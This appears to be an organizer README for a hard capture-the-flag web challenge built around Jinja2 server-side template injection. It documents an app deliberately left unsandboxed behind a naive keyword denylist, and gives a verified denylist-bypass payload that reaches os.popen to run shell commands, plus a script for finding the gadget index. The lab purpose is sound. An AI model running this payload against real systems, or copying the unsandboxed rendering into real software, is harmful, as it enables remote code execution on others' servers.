# Curly Zest

**Difficulty:** Hard
**Category:** web - server-side template injection (SSTI)

## Description

L3m0nCTF's webstore lets customers write a custom "Thank You" note
that gets shown on their order confirmation page - complete with a
couple of handy placeholders like `{{ customer_name }}` and
`{{ item }}`. Naturally, the devs added a filter to stop anyone from
getting cute with it.

```
http://<HOST>:<PORT>/
```

Black-box challenge: no source is given to players (see `dist/`).
Everything needed is discoverable from the running app.

## Organizer files (`organizer/`)

- `app.py` - the full Flask app
- `templates/`, `static/` - UI
- `requirements.txt`, `Dockerfile`, `entrypoint.sh`, `docker-compose.yml`
- `solve.py` - reference solve script (`requests`)

`dist/` is intentionally just a README - players interact with the
live service only.

## The bug

The note is rendered with a real, **unsandboxed** `jinja2.Template`
(not `SandboxedEnvironment`), so Jinja itself places no restriction on
attribute access. The only defense is a naive, case-insensitive
substring denylist checked against the raw request body before
rendering:

```
{%  __  class  mro  subclasses  base  import  system  popen  eval
exec  config  self  request  globals  builtins  lipsum  cycler
joiner  namespace
```

It's pure string matching - it doesn't parse or understand Jinja at
all, so it doesn't stop:

- Jinja's `~` string-concatenation operator, which builds any of those
  words at **render time** without ever writing them as one contiguous
  substring in the request body (all the filter ever inspects).
- Jinja's `[]` bracket attribute access, which falls back to
  `getattr()` when plain item-access fails - so a dynamically
  *concatenated* attribute name still resolves, where dot notation
  (which needs a static identifier at parse time) couldn't have taken
  one at all.

`{%` is blocked outright, so only `{{ }}` expression syntax is usable
- no `{% for %}` blocks.

## Intended solve path

1. Confirm real SSTI: `{{ 7*7 }}` in the note renders as `49`.
2. Try a classic copy-pasted SSTI payload - rejected with a generic
   "Your note contains disallowed content" message, confirming an
   active filter (not silent failure or plain reflection).
3. Fuzz individual words/substrings to map the denylist (section
   above).
4. Rebuild the classic MRO/`__subclasses__()` gadget chain using `~` to
   split every blocked keyword and `[]` instead of `.` for attribute
   access, e.g. `''['__cla'~'ss__']` instead of `''.__class__`.
5. **Deviation from the original design doc:** the doc's suggested
   "use a Jinja list comprehension inside `{{ }}` to search
   `__subclasses__()` for a class whose `__init__.__globals__` has
   `os`" does **not work** - plain `jinja2.Template` (verified against
   Jinja2 3.1.4/3.1.6) does not support Python-style list
   comprehensions in expression position at all (`{{ [c for c in ... ]
   }}` is a `TemplateSyntaxError`, not a sandboxing restriction). We
   also tried the filter-chain equivalent
   (`|selectattr(...)|map(...)`) and it isn't safe either - Jinja's
   dotted-attribute walker raises a hard `AttributeError` instead of
   filtering out items partway through the chain (a mix of gadget
   classes crashes it). **The real, verified solve uses a fixed
   numeric index into `__subclasses__()`** - exactly the fallback the
   design doc's own risk section anticipated ("the exact gadget class
   name/index... needs a quick test against the actual deployed
   version"). See "Deriving the gadget index" below for how that index
   was found and why it's stable for this image.
6. Final payload (verified working, see `organizer/solve.py`):
   ```
   {{ ''['_'~'_cla'~'ss_'~'_']['_'~'_mr'~'o_'~'_'][1]['_'~'_subclas'~'ses_'~'_']()[206]['_'~'_init_'~'_']['_'~'_globa'~'ls_'~'_']['os']['po'~'pen']('cat /flag.txt').read() }}
   ```
   `subclasses()[206]` is `contextlib._GeneratorContextManagerBase` in
   this exact pinned image - its `__init__.__globals__` holds a live
   reference to the `os` module. From there, `['os']['po'~'pen'](...)`
   is `os.popen(...)`, obfuscating the word "popen" with `~` the same
   way.
7. Submit the note; the rendered confirmation page shows the flag
   directly - SSTI needs no separate exfil channel, the render output
   *is* the response.

## Deriving the gadget index (for whoever redeploys this)

`__subclasses__()` ordering depends on the exact set and order of
classes defined process-wide at the moment it's called - i.e. on the
**exact** Python/Flask/Jinja2/gunicorn versions and even on whether the
process was started via `gunicorn` or a bare `python3` script (verified:
the same code gives index `206` under gunicorn but `238` under a bare
`python3 -c "import app"` in the identical container, because
gunicorn's own import graph runs first). This is real and expected -
it is not something a fixed index can be "more correct" about, it's
inherent to the technique.

Because of that, the index is **pinned to this exact image**
(`python:3.11-slim`, `Flask==3.0.3`, `Jinja2==3.1.4`, `gunicorn==22.0.0`
- see `requirements.txt`/`Dockerfile`), and was found by temporarily
adding a debug block to the bottom of `app.py` (gated on a
`GADGET_SEARCH` env var) that ran inside the actual gunicorn worker
process at import time and printed every `__subclasses__()` index whose
`__init__.__globals__` contains `os`. That block has since been
removed from `app.py` - it was organizer-only tooling, not part of the
shipped app. **If you bump any pinned version, you must re-derive the
index**, using the same approach:

1. Temporarily add to the bottom of `app.py`:
   ```python
   if os.environ.get("GADGET_SEARCH"):
       subs = "".__class__.__mro__[1].__subclasses__()
       print("total", len(subs), flush=True)
       for i, c in enumerate(subs):
           try:
               g = c.__init__.__globals__
           except Exception:
               continue
           if "os" in g:
               print(i, c.__module__, c.__qualname__, flush=True)
   ```
2. `docker compose build`, then
   `docker compose run --rm -e GADGET_SEARCH=1 curly-zest gunicorn --workers 2 --threads 4 --bind 0.0.0.0:5003 app:app`
   and read the candidate indices from stdout.
3. Pick a candidate from a core, always-imported module (we used
   `contextlib`, since `contextlib` is universally pulled in early);
   avoid picking one from a third-party package whose import timing
   could shift between minor version bumps.
4. Update `GADGET_INDEX` in `solve.py` (and the literal index in this
   README) and re-verify with `solve.py`.
5. Remove the temporary debug block from `app.py` again before
   shipping.

## Fake flags (decoys)

Three flag-shaped strings exist in the container, all format
`L3m0n{32 hex chars}` but only one is real:

| Path             | Status | Content pattern                           |
|------------------|--------|--------------------------------------------|
| `/flag.txt`      | REAL   | set from the `FLAG` env var at container start |
| `/app/flag.txt`  | fake   | `L3m0n{bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb}` (hardcoded) |
| `/tmp/flag.txt`  | fake   | `L3m0n{cccccccccccccccccccccccccccccccc}` (hardcoded) |

Since the intended vulnerability *is* arbitrary command execution via
`os.popen`, a player who reaches it could in principle `cat` any of the
three. The decoys exist so a player poking around the filesystem after
landing RCE doesn't mistake a leftover-looking file for the real flag.
The intended solve targets `/flag.txt` specifically. There is no route
in the app that discloses any of the three files other than through
this same SSTI-to-RCE chain.

## Verification performed

Built and ran the real Docker image (`docker compose up --build`) and,
against the live container:

- Confirmed `{{ 7*7 }}` renders as `49` (real SSTI, not reflection).
- Confirmed all 20 denylist keywords (`{%`, `__`, `class`, `mro`,
  `subclasses`, `base`, `import`, `system`, `popen`, `eval`, `exec`,
  `config`, `self`, `request`, `globals`, `builtins`, `lipsum`,
  `cycler`, `joiner`, `namespace`) individually trigger the generic
  "disallowed content" rejection.
- Confirmed the filter produces the acceptable false positive called
  out in the design doc: an innocent sentence containing "first class"
  is also rejected (expected, not a bug).
- Derived `GADGET_INDEX = 206` empirically against the actual running
  gunicorn worker (see above) and confirmed it is stable across a
  1-worker and a 2-worker run of the identical image.
- Ran `solve.py` end-to-end against the built container: obfuscated
  payload bypassed the denylist, `os.popen('cat /flag.txt').read()`
  executed, and the flag appeared directly on the rendered
  confirmation page.
- Confirmed the per-IP rate limit (30 submissions/60s) returns 429
  once exceeded.
- Confirmed there is no other disclosure path: `GET /flag.txt`,
  `GET /app.py`, `/debug`, `/console` all 404 - `debug=False`, no
  Werkzeug interactive debugger.
- Confirmed `/app/flag.txt` and `/tmp/flag.txt` exist with their
  hardcoded decoy content and are distinct from the real,
  env-var-driven `/flag.txt`.

## Before deploying

1. Confirm your orchestration uses the configured real `FLAG` value
   from `docker-compose.yml`. Leave the two decoy values in the
   `Dockerfile` alone.
2. Do **not** change the pinned versions in `requirements.txt` or the
   `python:3.11-slim` base image without re-deriving `GADGET_INDEX`
   (see above) and updating `solve.py` to match.
3. `docker compose up --build`, then run
   `python3 organizer/solve.py http://localhost:5003` to confirm.

## Manual testing steps (for a human, not the solve script)

1. `docker compose up --build` from `organizer/`.
2. Open `http://localhost:5003/`, place an order, and on the note page
   submit `{{ 7*7 }}` - confirm the confirmation page shows `49`.
3. Submit a classic payload like
   `{{ self.__init__.__globals__ }}` - confirm you get "Your note
   contains disallowed content" rather than a crash or the raw value.
4. Place a new order and submit exactly:
   ```
   {{ ''['_'~'_cla'~'ss_'~'_']['_'~'_mr'~'o_'~'_'][1]['_'~'_subclas'~'ses_'~'_']()[206]['_'~'_init_'~'_']['_'~'_globa'~'ls_'~'_']['os']['po'~'pen']('cat /flag.txt').read() }}
   ```
5. The confirmation page's note box should show the flag.
6. `curl http://localhost:5003/flag.txt` should 404, confirming there's
   no side-channel other than the SSTI itself.

## Included Solver

- [solve.py](solve.py)
